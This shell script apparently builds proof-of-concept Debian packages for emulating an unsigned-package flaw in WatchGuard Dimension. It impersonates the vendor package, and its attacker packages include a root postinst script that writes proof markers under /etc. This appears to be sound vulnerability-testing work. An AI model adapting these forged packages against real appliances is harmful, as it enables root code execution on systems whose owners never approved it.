#!/bin/sh
# Build the PoC .deb files used by the emulation (host-side; standard dpkg-deb, nothing is executed).
# usage: make_debs.sh <payload_dir>
set -eu
P=$1; S=$(mktemp -d); trap 'rm -rf "$S"' EXIT
mk() { # mk <pkgdir>   (control file on stdin, extra maintainer scripts as further args)
  mkdir -p "$S/$1/DEBIAN"; cat > "$S/$1/DEBIAN/control"; shift
  for f in "$@"; do cp "$f" "$S/$2/DEBIAN/$(basename "$f")"; chmod 755 "$S/$2/DEBIAN/$(basename "$f")"; done
}
mkdir -p "$P/stub" "$P/evil"
# (1) appliance-state stub: the genuine package identity (name/version/fields from the shipped control file)
mk stub_pkg <<'CTL'
Package: lsb-watchguard-dimension
Version: 2.3.2-752514
Section: admin
Architecture: amd64
Maintainer: WatchGuard Technologies <support@watchguard.com>
Homepage: http://www.watchguard.com
Description: WatchGuard Dimension (emulation stub registering the genuine package identity)
CTL
mkdir -p "$S/stub_pkg/opt/watchguard/dimension/share/wgpr_stub"
echo "emulation stub: registers lsb-watchguard-dimension 2.3.2-752514 in the dpkg database" > "$S/stub_pkg/opt/watchguard/dimension/share/wgpr_stub/README"
dpkg-deb -b --root-owner-group "$S/stub_pkg" "$P/stub/lsb-watchguard-dimension_2.3.2-752514_amd64.deb" >/dev/null
# (2) attacker-built packages: same Package name, arbitrary version, attacker maintainer scripts, no signature anywhere
post='#!/bin/sh
# attacker-controlled maintainer script, executed by dpkg with root privileges.
echo "PoC: attacker postinst running as uid=$(id -u) ($(id -un)) on $(hostname), argv=$*"
echo "written by attacker postinst: uid=$(id -u) pkg=$2" > /etc/REPLACEME
'
for spec in "up 9.9.9-attacker lsb-watchguard-dimension watchguard_dimension_poc_proof" \
            "down 1.0.0-attacker lsb-watchguard-dimension watchguard_dimension_poc_downgrade" \
            "other 9.9.9-attacker lsb-watchguard-other watchguard_dimension_poc_wrongname"; do
  set -- $spec; dir=evil_$1; ver=$2; name=$3; marker=$4
  mk $dir <<CTL
Package: $name
Version: $ver
Architecture: amd64
Maintainer: Attacker <attacker@example.invalid>
Description: unsigned package built by the PoC ($3 $2)
CTL
  printf '%s' "$post" | sed "s#/etc/REPLACEME#/etc/$marker#; s/attacker/attacker/" > "$S/$dir/DEBIAN/postinst"; chmod 755 "$S/$dir/DEBIAN/postinst"
  mkdir -p "$S/$dir/opt/watchguard/dimension/share/poc"; echo "attacker payload ($name $ver)" > "$S/$dir/opt/watchguard/dimension/share/poc/payload"
  dpkg-deb -b --root-owner-group "$S/$dir" "$P/evil/${name}_${ver}_amd64.deb" >/dev/null
done
ls -la "$P/stub" "$P/evil"
